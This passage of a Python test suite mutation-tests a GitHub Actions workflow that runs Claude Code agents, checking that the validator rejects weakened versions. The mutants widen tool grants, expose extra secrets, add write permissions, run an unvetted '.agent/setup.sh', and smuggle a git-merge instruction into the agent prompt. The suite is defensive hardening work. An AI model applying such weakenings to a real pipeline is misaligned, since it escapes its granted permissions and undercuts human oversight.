                    (args('Bash(git log *)"', 'Bash(git log *),Bash(cd worktrees/*)"'),
                     "reaches no worktree"),
                    (args("Write only the paths the brief lists under Owns", "Write what you need"),
                     "the lot builder writes only its Owns"),
                    (args("Another lot of your wave is writing its own paths at the same moment", "You are alone"),
                     "the lot builder writes only its Owns"),
                    (args("work the brief asks for that is missing, ", ""),
                     "looks for work the brief asks for that is missing"),
                    (settings('"CLAUDE_CODE_DISABLE_BACKGROUND_TASKS":"1",', ""),
                     "the read fence and its six variables"),
                    (settings('"CLAUDE_CODE_SUBAGENT_MODEL_FORCE":"1",', ""),
                     "the read fence and its six variables"),
                    (settings('"CLAUDE_CODE_SUBAGENT_MODEL":"claude-opus-5-5"',
                              '"CLAUDE_CODE_SUBAGENT_MODEL":"claude-sonnet-5"'),
                     "the read fence and its six variables")))

    def test_single_issue_grant_is_not_widened_by_epic_mode(self):
        def mutate(wf):
            st = claude_step(wf, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"Read,Glob,Grep"', '"Read,Glob,Grep,Agent(lot-builder),Bash(git commit *)"')
        self.assert_fails_with(mutated(mutate), "is not on the exact list")

    def test_epic_pre_model_mutants_are_rejected(self):
        def a_worktree_step(wf):
            js = job_steps(wf, "agent-epic")
            js.insert(js.index(epic_step(wf, "model")), {
                "id": "worktrees", "name": "Give every lot its own worktree",
                "env": {"LOTS": "${{ needs.route.outputs.lots }}"},
                "run": 'for n in $LOTS; do git worktree add -q -b "lot/$n" "worktrees/lot-$n" HEAD; done\n'})

        def a_git_identity(wf):
            st = epic_step(wf, "snapshot")
            st["run"] += "git config user.name 'github-actions[bot]'\n"

        def a_review_directory(wf):
            st = epic_step(wf, "snapshot")
            st["run"] = st["run"].replace("mkdir -p .agent\n", "mkdir -p .agent/review\n")

        def briefs_from_api(wf):
            st = epic_step(wf, "snapshot")
            st["run"] = st["run"].replace('cp -R "$RUNNER_TEMP/epic/briefs" .agent/briefs', "true")

        def download_conditional(wf):
            next(s for s in job_steps(wf, "agent-epic")
                 if str(s.get("uses", "")).startswith("actions/download-artifact@"))["if"] = "false"

        self.cases(((a_worktree_step, "every lot builds in the checkout"),
                    (a_git_identity, "every lot builds in the checkout"),
                    (a_review_directory, "makes no .agent/review/ directory"),
                    (briefs_from_api, "route's plan and briefs"),
                    (download_conditional, "downloads route's plan, once")))

    def test_epic_prompt_mutants_are_rejected(self):
        def cut(text, new):
            def mutate(wf):
                st = epic_step(wf, "model")
                self.assertIn(text, st["with"]["prompt"])
                st["with"]["prompt"] = st["with"]["prompt"].replace(text, new)
            mutate.__name__ = text[:40]
            return mutate

        self.cases(((cut("After the last wave you finish the integration", "Then stop"),
                     "finishes the integration after the last wave"),
                    (cut("git diff --output=.agent/review-lot-<n>.diff <base> -- <the paths the lot owns>",
                         "the lot's files"), "hands each lot reviewer the lot's diff"),
                    (cut("The files listed in .github/agent-integrator-paths are yours, never a builder's",
                         "Anyone may edit any file"), "keeps the integrator paths its own"),
                    (cut("Run no git command that writes — no add, commit, stash, checkout, reset, "
                         "merge, branch or push", "Commit each lot"), "run no git command that writes"),
                    (cut("Run no git command that writes", "Run no git command that writes; first run "
                         "cd worktrees/lot-1 && git merge agent-epic, then"), "run no git command that writes"),
                    (cut("the lane adds which issues it closes and the lots it skipped",
                         "the lane adds a reference to every lot for a human to close"),
                     "says the lane writes which issues the pull request closes"),
                    (cut("When this lane grants you a build or a lint command, run it before you finish",
                         "Finish"), "asks for the build and the lint")))

    def test_epic_collect_mutants_are_rejected(self):
        def against_head(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace('git diff --cached --binary "$BASE" > .agent/agent.patch',
                                          "git diff --cached --binary > .agent/agent.patch")

        def worktrees_excluded(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace("git add -A -- . ':(exclude).agent'\n",
                                          "git add -A -- . ':(exclude).agent' ':(exclude)worktrees'\n")

        def worktrees_unstaged(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace("git add -A -- . ':(exclude).agent'\n",
                                          "git add -A -- . ':(exclude).agent'\n"
                                          "git rm -r -q -f --cached --ignore-unmatch -- worktrees\n")

        def history_read(wf):
            st = collect(wf, "agent-epic")
            st["run"] = st["run"].replace('git diff --cached --binary "$BASE" > .agent/agent.patch',
                                          'git diff --cached --binary "$BASE" > .agent/agent.patch\n'
                                          'git log --format=%s "$BASE"..HEAD > .agent/lots.txt')

        def base_from_the_runner(wf):
            collect(wf, "agent-epic")["env"]["BASE"] = "${{ steps.snapshot.outputs.base }}"

        self.cases(((against_head, "diffs the staged checkout against the event's commit"),
                    (worktrees_excluded, "diffs the staged checkout against the event's commit"),
                    (worktrees_unstaged, "diffs the staged checkout against the event's commit"),
                    (history_read, "reads nothing off the history"),
                    (base_from_the_runner, "owes a RED run for exactly the lots")))

    def test_epic_collect_takes_the_one_checkout_beside_a_gitignored_worktrees(self):
        """The real epic Collect on a repository shaped like the job's: every
        lot wrote the one checkout and nothing was committed, and a gitignored
        worktrees/ sits in it — as on any runner or clone that made one. An
        exclude naming worktrees/ made `git add` refuse the whole stage (git
        2.50.1), which failed every such Collect; the change is taken, and
        nothing under worktrees/ or .agent/ is."""
        with tempfile.TemporaryDirectory() as tmp:
            env = self.git_fixture(tmp)
            t = Path(tmp)

            def git(*args):
                return subprocess.run(["git"] + list(args), cwd=tmp, env=env, check=True,
                                      capture_output=True, text=True).stdout.strip()

            (t / ".gitignore").write_text("worktrees/\n")
            git("add", ".gitignore")
            git("commit", "-qm", "ignore worktrees")
            base = git("rev-parse", "HEAD")
            (t / "worktrees/lot-12").mkdir(parents=True)
            (t / "worktrees/lot-12/stray.txt").write_text("not the change\n")
            (t / "src").mkdir()
            (t / "src/a.txt").write_text("lot twelve\n")
            (t / "src/b.txt").write_text("lot thirteen\n")
            (t / ".agent/briefs").mkdir(parents=True)
            (t / ".agent/pr-body.md").write_text("body\n")
            (t / ".agent/epic.md").write_text("the epic\n")
            (t / ".agent/plan.json").write_text("{}\n")
            (t / ".agent/briefs/12.md").write_text("brief\n")
            (t / ".agent/review-lot-12.diff").write_text("the lot's diff\n")
            (t / ".agent/red-run-12.txt").write_text("$ make test\nexit 1\n")
            env.update(BASE=base, RED_LOTS="12", MODEL_OUTCOME="success")
            result = run_bash(collect(BASE, "agent-epic")["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            patch_text = (t / ".agent/agent.patch").read_text()
            self.assertIn("lot twelve", patch_text)
            self.assertIn("lot thirteen", patch_text)
            self.assertNotIn("worktrees/", patch_text)
            self.assertNotIn(".agent/", patch_text)
            self.assertEqual(git("rev-parse", "HEAD"), base)
            for gone in ("epic.md", "briefs", "plan.json"):
                self.assertFalse((t / ".agent" / gone).exists(), gone)
            # The reviewers' evidence rides in the artefact.
            self.assertTrue((t / ".agent/review-lot-12.diff").exists())
            self.assertFalse((t / ".agent/lots.txt").exists())

    def test_lots_job_weakened_is_rejected(self):
        def token_job_wide(w):
            w["jobs"]["lots"]["env"] = {"GH_TOKEN": "${{ secrets.GITHUB_TOKEN }}"}

        def another_secret(w):
            step(w, "lots", "check")["env"]["X_TOKEN"] = "${{ secrets.AGENT_PAT }}"

        def ignorable(w):
            step(w, "lots", "check")["continue-on-error"] = True

        def extra_run(w):
            job_steps(w, "lots").insert(1, {"name": "x", "run": "bash .agent/setup.sh"})

        def writes(w):
            w["jobs"]["lots"]["permissions"] = {"contents": "write", "issues": "read"}

        def issues_write(w):
            w["jobs"]["lots"]["permissions"] = {"contents": "read", "issues": "write"}

        def outcome_unheard(w):
            del step(w, "lots", "check")["env"]["MODEL_OUTCOME"]

        def outcome_from_a_file(w):
            step(w, "lots", "check")["env"]["MODEL_OUTCOME"] = "${{ needs.agent-epic.outputs.collect_problem }}"

        def a_status_file(w):
            js = job_steps(w, "lots")
            js.insert(js.index(step(w, "lots", "check")), {
                "id": "trusted", "env": {"LOTS": "${{ needs.route.outputs.lots }}"},
                "run": 'for n in $LOTS; do printf \'%s unverified\\n\' "$n" >> "$RUNNER_TEMP/lots-in/lots.txt"; done\n'})

        self.cases(((token_job_wide, "job `lots` references no secret but its own read token"),
                    (another_secret, "job `lots` references no secret but its own read token"),
                    (ignorable, "runs the tested script and nothing else, unconditionally"),
                    (extra_run, "runs the tested script and nothing else, unconditionally"),
                    (writes, "job `lots` holds exactly contents: read and issues: read"),
                    (issues_write, "job `lots` holds exactly contents: read and issues: read"),
                    (outcome_unheard, "runs the tested script and nothing else, unconditionally"),
                    (outcome_from_a_file, "runs the tested script and nothing else, unconditionally"),
                    (a_status_file, "no step writes or reads a lot status file")))

    def test_lots_refuses_an_unowned_path_whatever_the_model_outcome(self):
        """The real `lots` step on the raw artefact: a path no built lot owns
        refuses the run, its reason on `problem`, after a model step that
        failed exactly as after one that finished — salvage closes nothing,
        and it opens no way round ownership. An owned path passes."""
        check = step(BASE, "lots", "check")
        for outcome in ("failure", "success"):
            for path, refused in (("stray/new.txt", True), ("owned/new.txt", False)):
                with self.subTest(outcome=outcome, path=path), tempfile.TemporaryDirectory() as tmp:
                    t = Path(tmp)
                    (t / "epic").mkdir()
                    (t / "agent").mkdir()
                    (t / "epic/plan.json").write_text(json.dumps(
                        {"epic": 1, "lots": [{"issue": 10, "owns": ["owned/"]}], "skipped": []}))
                    (t / "agent/agent.patch").write_text(
                        "diff --git a/%s b/%s\nnew file mode 100644\n--- /dev/null\n+++ b/%s\n"
                        "@@ -0,0 +1 @@\n+x\n" % (path, path, path))
                    (t / "agent/pr-body.md").write_text("Body. Closes #10.\n")
                    # GH_REPO malformed: the one branch that would read GitHub
                    # (whether the epic closes) answers without the network.
                    env = {"PATH": tool_path("git", "python3"), "RUNNER_TEMP": tmp,
                           "GITHUB_OUTPUT": str(t / "out"), "GITHUB_STEP_SUMMARY": str(t / "summary"),
                           "HOME": tmp, "GH_TOKEN": "", "GH_REPO": "not a repository",
                           "MODEL_OUTCOME": outcome, "STOP_REASON": ""}
                    # Its own repository: `lots` applies the patch to a throwaway
                    # index, and git writes that index's blobs into the object
                    # store of whatever checkout it runs in — never this one's.
                    repo = t / "repo"
                    (repo / ".github").mkdir(parents=True)
                    for name in ("agent-plan-epic", "agent-neutralise", "agent-integrator-paths"):
                        shutil.copy2(ROOT / ".github" / name, repo / ".github" / name)
                    for args in (["init", "-q"], ["add", "-A"],
                                 ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "base"]):
                        subprocess.run(["git", *args], cwd=repo, check=True, env={**env, "PATH": env["PATH"]},
                                       capture_output=True)
                    result = run_bash(check["run"], repo, env)
                    if refused:
                        self.assertNotEqual(result.returncode, 0)
                        self.assertIn("problem=the patch writes a path that no lot built in this run owns",
                                      (t / "out").read_text())
                        self.assertFalse((t / "lots/pr-body.md").exists())
                    else:
                        self.assertEqual(result.returncode, 0, result.stderr)
                        body = (t / "lots/pr-body.md").read_text()
                        self.assertEqual("Closes #10" in body.splitlines(), outcome == "success", body)


if __name__ == "__main__":
    unittest.main(verbosity=2)
